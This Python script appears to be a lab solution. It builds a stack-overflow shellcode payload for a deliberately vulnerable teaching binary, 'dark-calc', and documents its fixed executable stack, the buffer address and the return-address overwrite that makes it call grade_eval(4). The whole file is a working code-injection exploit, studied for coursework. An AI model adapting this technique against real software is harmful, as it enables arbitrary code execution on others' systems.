#!/usr/bin/env python3
"""Task 2: build the payload for attack/dark-calc (stack code execution).

Why the stack is usable here
---------------------------
`dark-calc` links a constructor `init_fixed_stack` (0x401add, registered in
`.init_array`) that runs before `main`:

    mmap(0x721000000000, 0x802000, PROT_READ|PROT_WRITE|PROT_EXEC,
         MAP_PRIVATE|MAP_ANONYMOUS|MAP_FIXED_NOREPLACE, -1, 0)

i.e. it maps a **fixed, executable** stack, sets the first page (guard) and the
page at 0x721000801000 to PROT_NONE, and stores
`fixed_stack_top = 0x721000801000`.  `__wrap_main` then sets `%rsp` to that
value before calling `main`.  So both the location and the executability of
our buffer are known in advance.

Where expression[] lives
------------------------
    __wrap_main: mov rsp, [fixed_stack_top]   rsp = 0x721000801000
    call main                                 rsp = 0x721000800ff8
    main: push rbp                            rbp = 0x721000800ff0
    main: call input                          rsp = 0x721000800fe8
    input: push rbp                           rbp = 0x721000800fe0
    input: sub rsp,0x10                       rsp = 0x721000800fd0
    expression = rbp-0x10                       = 0x721000800fd0

`grade_eval(4)` prints "Hope A will be your grade!".  The buffer and
0x401a87 are more than 32 bits apart, so `call rel32` cannot reach it; we load
the absolute address into a register and `call rax`.

The shellcode (32 bytes, no NUL/0x0a constraints on the first 16 bytes)
-----------------------------------------------------------------------
    buffer+0:
      bf 04 00 00 00    mov  edi,4            ; grade = 4
      b8 87 1a 40 00    mov  eax,0x401a87     ; &grade_eval
      48 83 ec 10       sub  rsp,0x10         ; 2 reasons, see below
      ff d0             call rax              ; grade_eval(4)
    buffer+16:                               ; <- return address pushed by call
      6a 3c             push 60
      58                pop  rax
      31 ff             xor  edi,edi
      0f 05             syscall               ; exit(0)
    buffer+24:
      d0 0f 80 00 10 72 00 00                 ; input's return address = buffer

Why `sub rsp,0x10` before the call:
  * ABI: `input()`'s `ret` leaves %rsp = 0x721000800ff0 (16-byte aligned); a
    `call` pushes 8 bytes so `grade_eval` would be entered with
    %rsp % 16 == 8 -- but only if we do not move %rsp first.  Subtracting 16
    keeps %rsp % 16 == 8 at `grade_eval`'s entry.
  * Layout: it moves `grade_eval`'s frame *below* the buffer, so the callee
    cannot overwrite the cleanup stub at buffer+16 (without it, the pushed %rbp
    and the local `grade` land on top of it and the process dies instead of
    returning).

`call rax` itself pushes the address of the cleanup stub (buffer+16) on the
stack; when `grade_eval` returns it jumps there, `exit(0)` runs, and the
program terminates cleanly with the grade message already printed.

Payload layout (32 bytes):

    0x00..0x0f  mov edi,4 ; mov eax,0x401a87 ; sub rsp,0x10 ; call rax
    0x10..0x17  cleanup stub (push 60 ; pop rax ; xor edi,edi ; syscall)
    0x18..0x1f  0x721000800fd0   input's overwritten return address
"""
import struct
import sys

p64 = lambda x: struct.pack("<Q", x)

BUFFER = 0x721000800FD0        # address of expression[0] in input()
GRADE_EVAL = 0x401A87          # void grade_eval(int grade)

stage1 = bytes([
    0xBF, 0x04, 0x00, 0x00, 0x00,     # mov edi, 4
    0xB8, 0x87, 0x1A, 0x40, 0x00,     # mov eax, 0x401a87
    0x48, 0x83, 0xEC, 0x10,           # sub rsp, 0x10
    0xFF, 0xD0,                       # call rax
])
cleanup = bytes([
    0x6A, 0x3C,                       # push 60
    0x58,                             # pop rax
    0x31, 0xFF,                       # xor edi, edi
    0x0F, 0x05,                       # syscall  (exit(0))
])

payload = stage1                         #  0..15
payload += cleanup.ljust(8, b"\x90")     # 16..23
payload += p64(BUFFER)                   # 24..31  return into the buffer
assert len(payload) == 32

sys.stdout.buffer.write(payload)
